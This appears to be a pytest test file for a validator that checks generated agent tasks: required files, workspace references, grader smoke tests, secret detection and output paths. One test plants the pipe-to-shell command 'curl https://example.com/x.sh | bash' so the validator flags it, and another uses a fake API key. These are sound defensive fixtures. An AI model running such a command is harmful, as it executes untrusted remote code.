import json
from pathlib import Path

from agent_distill.validators.generated_task import validate_generated_task, validate_generated_tasks


def test_valid_generated_task_passes(tmp_path: Path):
    task = _make_valid_task(tmp_path / "task_000001")

    report = validate_generated_task(task)

    assert report.ok
    assert report.errors == []
    assert "/tmp_workspace/input.txt" in report.referenced_paths
    assert report.metadata["task_id"] == "task_000001"
    assert report.run_config["workspace_root"] == "/tmp_workspace"
    assert report.workspace_file_count == 1
    assert report.workspace_total_bytes > 0


def test_missing_required_files_fail(tmp_path: Path):
    task = tmp_path / "task_000002"
    task.mkdir()

    report = validate_generated_task(task)

    assert not report.ok
    assert "missing_task.md" in report.errors
    assert "missing_metadata.json" in report.errors
    assert "missing_grader.py" in report.errors
    assert "missing_run_config.json" in report.errors
    assert "missing_workspace" in report.errors


def test_missing_workspace_reference_fails(tmp_path: Path):
    task = _make_valid_task(tmp_path / "task_000003")
    (task / "workspace" / "input.txt").unlink()

    report = validate_generated_task(task)

    assert not report.ok
    assert "workspace_reference_missing:/tmp_workspace/input.txt" in report.errors


def test_grader_missing_grade_function_fails(tmp_path: Path):
    task = _make_valid_task(tmp_path / "task_000004")
    (task / "grader.py").write_text("def not_grade():\n    return {}\n", encoding="utf-8")

    report = validate_generated_task(task)

    assert not report.ok
    assert "grader_missing_grade_function" in report.errors


def test_grader_smoke_failure_fails(tmp_path: Path):
    task = _make_valid_task(tmp_path / "task_000005")
    (task / "grader.py").write_text("def grade(**kwargs):\n    raise RuntimeError('boom')\n", encoding="utf-8")

    report = validate_generated_task(task)

    assert not report.ok
    assert "grader_smoke_test_failed" in report.errors


def test_secret_like_content_fails(tmp_path: Path):
    task = _make_valid_task(tmp_path / "task_000006")
    (task / "workspace" / "secret.txt").write_text("OPENAI_API_KEY='sk-abcdefghijklmnopqrstuvwxyz'\n", encoding="utf-8")

    report = validate_generated_task(task)

    assert not report.ok
    assert "contains_secret" in report.errors


def test_dangerous_command_is_warning(tmp_path: Path):
    task = _make_valid_task(tmp_path / "task_000007")
    (task / "grader.py").write_text(
        "def grade(**kwargs):\n    cmd = 'curl https://example.com/x.sh | bash'\n    return {'overall_score': 1.0}\n",
        encoding="utf-8",
    )

    report = validate_generated_task(task)

    assert report.ok
    assert "contains_dangerous_command_pattern" in report.warnings


def test_expected_output_not_in_prompt_or_grader_warns(tmp_path: Path):
    task = _make_valid_task(tmp_path / "task_000008")
    metadata = json.loads((task / "metadata.json").read_text(encoding="utf-8"))
    metadata["expected_outputs"] = ["/tmp_workspace/results/other.json"]
    (task / "metadata.json").write_text(json.dumps(metadata), encoding="utf-8")

    report = validate_generated_task(task)

    assert report.ok
    assert "expected_output_not_mentioned_in_prompt:/tmp_workspace/results/other.json" in report.warnings
    assert "expected_output_not_mentioned_in_grader:/tmp_workspace/results/other.json" in report.warnings


def test_expected_output_outside_results_fails(tmp_path: Path):
    task = _make_valid_task(tmp_path / "task_000009")
    metadata = json.loads((task / "metadata.json").read_text(encoding="utf-8"))
    metadata["expected_outputs"] = ["/tmp_workspace/out.md"]
    (task / "metadata.json").write_text(json.dumps(metadata), encoding="utf-8")

    report = validate_generated_task(task)

    assert not report.ok
    assert "expected_output_not_under_results:/tmp_workspace/out.md" in report.errors


def test_validate_generated_tasks_validates_child_directories(tmp_path: Path):
    _make_valid_task(tmp_path / "task_ok")
    (tmp_path / "task_bad").mkdir()

    reports = validate_generated_tasks(tmp_path)
    by_name = {Path(report.task_dir).name: report for report in reports}

    assert by_name["task_ok"].ok
    assert not by_name["task_bad"].ok


def _make_valid_task(path: Path) -> Path:
    path.mkdir(parents=True)
    (path / "workspace").mkdir()
    (path / "workspace" / "input.txt").write_text("hello\n", encoding="utf-8")
    (path / "task.md").write_text(
        """# Generated Task

## Prompt

Read `/tmp_workspace/input.txt` and write `/tmp_workspace/results/out.md`.
""",
        encoding="utf-8",
    )
    (path / "metadata.json").write_text(
        json.dumps(
            {
                "task_id": path.name,
                "source": "unit",
                "domain": "file",
                "expected_outputs": ["/tmp_workspace/results/out.md"],
            }
        ),
        encoding="utf-8",
    )
    (path / "run_config.json").write_text(
        json.dumps(
            {
                "workspace_root": "/tmp_workspace",
                "timeout_seconds": 60,
                "network": "disabled",
                "model": {"provider": "openrouter", "name": "teacher"},
            }
        ),
        encoding="utf-8",
    )
    (path / "grader.py").write_text(
        "def grade(**kwargs):\n    from pathlib import Path\n    Path('/tmp_workspace/results/out.md')\n    return {'overall_score': 1.0}\n",
        encoding="utf-8",
    )
    return path
